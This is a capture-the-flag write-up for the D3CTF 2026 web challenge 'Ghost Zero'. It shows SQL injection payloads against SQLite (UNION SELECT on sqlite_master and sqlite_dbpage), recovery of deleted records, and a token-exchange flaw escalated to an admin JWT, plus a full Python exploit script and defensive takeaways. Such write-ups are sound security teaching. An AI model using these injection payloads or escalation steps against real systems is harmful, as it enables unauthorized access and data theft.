<!-- 来源：https://ghproxy.net/https://raw.githubusercontent.com/hax1ng/d3ctf-2026-writeups/main/web/ghost-zero/README.md ｜ 抓取：2026-10-13 17:51 ｜ 发布：unknown -->
# Ghost Zero Writeup

> 赛事：D3CTF2026 ｜ 方向：web ｜ 原文：https://ghproxy.net/https://raw.githubusercontent.com/hax1ng/d3ctf-2026-writeups/main/web/ghost-zero/README.md
> 发布日期：**未能从页面识别（unknown）** ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

# Ghost Zero Writeup

**Category:** Web  
**Flag:** `d3ctf{S3@RcHFoR_hlDd3n_ZERo_Gh0st_1nTerfacE_CrAcKltr1ghtyeah0}`

## The short version

The site looked like a simple anime search page, but every search was wrapped in a custom encrypted protocol.

The route to the flag was:

1. Reimplement the browser's encryption protocol.
2. Find SQL injection in the encrypted search query.
3. Use SQLite's `sqlite_dbpage` virtual table to download the raw database pages.
4. Find a deleted database record pointing to a hidden PCAP file.
5. Read the PCAP and discover the hidden operation `/ddddddtestStat`.
6. Ask that operation for a legitimate exchange ticket.
7. Abuse `/api/auth/exchange`, which upgrades even a normal session ticket into an admin token.
8. Request `/api/flag` with the admin token.

## 1. Looking at the frontend

The homepage loaded two useful JavaScript files:

```text
/assets/index-cTcmaRYN.js
/assets/crypto.worker-DW2VSort.js
```

The main script only handled the terminal-looking interface. The interesting code was in the Web Worker.

The worker performed the following steps:

1. `POST /api/session/guest` to receive a guest JWT.
2. Generate a P-256 ECDH key pair in the browser.
3. Send the public key to `POST /api/transport/bootstrap`.
4. Derive two AES-256-GCM keys with HKDF:

```text
ghost-packet:c2s
ghost-packet:s2c
```

5. Encrypt requests such as:

```json
{
  "target": "search",
  "body": {
    "q": "hello"
  }
}
```

6. Send the encrypted envelope to `POST /api/gateway`.

In simple terms, the application put its API request inside a locked box. This did not make the application secure—it only meant I had to copy the browser's method for opening and closing the box.

### Important packet format

The AES-GCM additional authenticated data, or AAD, was a canonical JSON object:

```json
{
  "direction": "c2s",
  "seq": 1,
  "sid": "session UUID",
  "ts": 1784985233208,
  "v": 1
}
```

The actual plaintext was:

```json
{
  "target": "search",
  "body": {
    "q": "test"
  }
}
```

The keys inside each JSON object had to be sorted exactly like the worker did. AES-GCM will reject the packet if even one byte of the AAD differs.

I wrote a small Python client using:

```python
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
```

After that, calling an encrypted operation looked like this:

```python
client.call("search", {"q": "test"})
```

## 2. The search was injectable

Normal searches returned an anime database. An empty search returned the first ten rows.

The first strong sign of SQL injection was:

```text
' OR 1=1--
```

That returned every visible row. A three-column `UNION` also worked:

```sql
zzzz' UNION SELECT 999,'TITLE','SUMMARY'--
```

The server returned:

```json
{
  "id": 999,
  "title": "TITLE",
  "summary": "SUMMARY"
}
```

SQLite was confirmed with:

```sql
zzzz' UNION SELECT 999,sqlite_version(),'SUMMARY'--
```

This returned SQLite version `3.53.2`.

The vulnerable query was probably similar to:

```sql
SELECT id, title, summary
FROM knowledge_base
WHERE title LIKE '%<user input>%'
   OR summary LIKE '%<user input>%';
```

The important mistake was placing the search text directly inside SQL rather than using a parameterized query.

## 3. Dumping the database schema

The schema was available from `sqlite_master`:

```sql
zzzz' UNION SELECT
  999,
  group_concat(name, '|'),
  group_concat(sql, char(10))
FROM sqlite_master--
```

It revealed four tables:

```sql
CREATE TABLE knowledge_base (
    id INTEGER PRIMARY KEY,
    title TEXT NOT NULL,
    summary TEXT NOT NULL
);

CREATE TABLE "logs??" (
    id INTEGER PRIMARY KEY,
    "text???" TEXT NOT NULL
);

CREATE TABLE User (
    id INTEGER PRIMARY KEY,
    username TEXT NOT NULL,
    hash TEXT NOT NULL
);

CREATE TABLE "q_8f3c1a72d90e4b65" (
    id INTEGER PRIMARY KEY,
    "r4" TEXT NOT NULL
);
```

The strangely named table contained JSON records describing downloadable packet captures:

```sql
zzzz' UNION SELECT
  id,
  "r4",
  'x'
FROM "q_8f3c1a72d90e4b65"--
```

There were several ordinary captures, but they did not lead to the flag. The `logs??` table even contained a deliberately silly fake flag assembled from Base64 fragments.

That was a good reminder not to trust every flag-looking string in a CTF.

## 4. Recovering deleted SQLite data

The challenge was named **Ghost Zero**, so deleted or “ghost” data was worth investigating.

SQLite exposed the `sqlite_dbpage` virtual table. It returns the raw bytes of each database page. I used:

```sql
zzzz' UNION SELECT
  pgno,
  hex(data),
  'x'
FROM sqlite_dbpage--
```

The database had five pages, each 4096 bytes long. The response fields mapped like this:

```text
id      -> page number
title   -> hexadecimal page data
summary -> unused filler
```

The pages could be reconstructed in Python:

```python
result = client.call("search", {
    "q": "zzzz' UNION SELECT pgno,hex(data),'x' FROM sqlite_dbpage--"
})

pages = {
    int(row["id"]): bytes.fromhex(row["title"])
    for row in result["data"]["rows"]
}

with open("archive.db", "wb") as f:
    for page_number in range(1, max(pages) + 1):
        f.write(pages[page_number])
```

The resulting file was a healthy SQLite database:

```console
$ file archive.db
archive.db: SQLite 3.x database

$ sqlite3 archive.db 'PRAGMA integrity_check'
ok
```

Running `strings` over the raw file exposed a record that no longer appeared in normal SQL queries:

```console
$ strings -a archive.db | grep Ghost_Zero
{"tag":"Ghost_Zero","deleted":true,
 "storagePath":"/app/data/test/7f9c18a2e44d/fe291443882d55af94bff1f9cddffb73.pcap",
 "downloadPath":"/test/7f9c18a2e44d/fe291443882d55af94bff1f9cddffb73.pcap",
 "bytes":3048,
 "sha256":"1829670b437f5d952df05bb7b4440772372e83c22ec799452d5da08a7957204b"}
```

Why was it still there? Deleting a SQLite row usually marks its space as reusable. It does not necessarily overwrite all of the old bytes immediately. The normal table view had forgotten the row, but its remains were still sitting inside the database page.

That was the “ghost.”

## 5. Reading the deleted PCAP

The deleted record provided a public download path:

```console
$ curl -sk \
  https://rvy6cm42jerf3nscaphigdacvbu.cloud.d3c.tf/test/7f9c18a2e44d/fe291443882d55af94bff1f9cddffb73.pcap \
  -o ghost_zero.pcap
```

Its checksum matched:

```text
1829670b437f5d952df05bb7b4440772372e83c22ec799452d5da08a7957204b
```

TShark showed three interesting HTTP requests:

```console
$ tshark -r ghost_zero.pcap -Y http

GET  /health
POST /ddddddtestStat
POST /api/auth/exchange
```

The hidden request body was:

```json
{
  "principal": "ops-root",
  "mode": "bootstrap",
  "credentialType": "temporary"
}
```

The response contained an `admin-bootstrap` exchange ticket, followed by a request to:

```text
/api/auth/exchange
```

The JWTs stored in the old capture were expired and had placeholder signatures, so replaying them was not the solution. The useful information was the hidden operation name and the ticket-exchange workflow.

## 6. Calling the hidden operation

Requesting `/ddddddtestStat` directly over HTTP returned a 404. However, using it as the encrypted gateway's `target` worked:

```python
ticket_response = guest_client.call(
    "/ddddddtestStat",
    {
        "principal": "ops-root",
        "mode": "bootstrap",
        "credentialType": "temporary"
    }
)
```

The leading slash mattered. `ddddddtestStat` without it returned `operation unavailable`.

As a guest, the newly issued ticket looked safe at first:

```json
{
  "typ": "ticket",
  "scope": "session",
  "sub": "guest-...",
  "iss": "ghost-packet-auth",
  "aud": "ghost-packet-ticket",
  "exp": 1784987015
}
```

It was a real, currently valid, server-signed ticket—but its scope was only `session`.

## 7. The authorization mistake

I sent that ordinary session ticket to the exchange endpoint:

```python
exchange = requests.post(
    BASE + "/api/auth/exchange",
    json={
        "ticket": ticket,
        "grantType": "legacy-bootstrap"
    }
)

admin_token = exchange.json()["token"]
```

The endpoint correctly verified that the ticket was signed, but it failed to enforce the ticket's scope and subject. It returned:

```json
{
  "typ": "access",
  "role": "admin",
  "sub": "ops-root",
  "iss": "ghost-packet-auth",
  "aud": "ghost-packet-api"
}
```

This is the central authorization bug:

> “This ticket is genuine” was incorrectly treated as “this ticket is allowed to become an administrator.”

Authentication and authorization are different questions. A valid signature proves who issued a ticket, but the server must still check what that ticket is allowed to do.

## 8. Getting the flag

The admin JWT worked on the otherwise protected flag route:

```python
flag = requests.get(
    BASE + "/api/flag",
    headers={"Authorization": f"Bearer {admin_token}"}
)

print(flag.text)
```

Response:

```json
{
  "flag": "d3ctf{S3@RcHFoR_hlDd3n_ZERo_Gh0st_1nTerfacE_CrAcKltr1ghtyeah0}"
}
```

## Final exploit chain

Here is the final part of the exploit using the encrypted client helper:

```python
import requests

BASE = "https://rvy6cm42jerf3nscaphigdacvbu.cloud.d3c.tf"

# This helper implements the ECDH/HKDF/AES-GCM protocol copied
# from crypto.worker-DW2VSort.js.
guest = Client()

# The deleted PCAP revealed this hidden target.
ticket_data = guest.call(
    "/ddddddtestStat",
    {
        "principal": "ops-root",
        "mode": "bootstrap",
        "credentialType": "temporary"
    }
)

ticket = ticket_data["data"]["exchangeTicket"]

# The endpoint does not enforce the ticket's "session" scope.
exchange = requests.post(
    BASE + "/api/auth/exchange",
    json={
        "ticket": ticket,
        "grantType": "legacy-bootstrap"
    }
)
exchange.raise_for_status()
admin_token = exchange.json()["token"]

# The final endpoint does not use the encrypted transport.
response = requests.get(
    BASE + "/api/flag",
    headers={"Authorization": f"Bearer {admin_token}"}
)

print(response.json()["flag"])
```

## Takeaways

- Encryption does not repair SQL injection. It only hides the malicious query while it travels over the network.
- Parameterized SQL queries should be used instead of inserting text directly into a query.
- Deleted SQLite records can remain recoverable in raw database pages.
- Packet captures and debug artifacts should not be left on production systems.
- A valid signed token must still have its type, scope, subject, audience, and intended grant checked.
- Authentication answers “is this token genuine?” Authorization answers “is it allowed to perform this action?” The exchange endpoint only answered the first question.


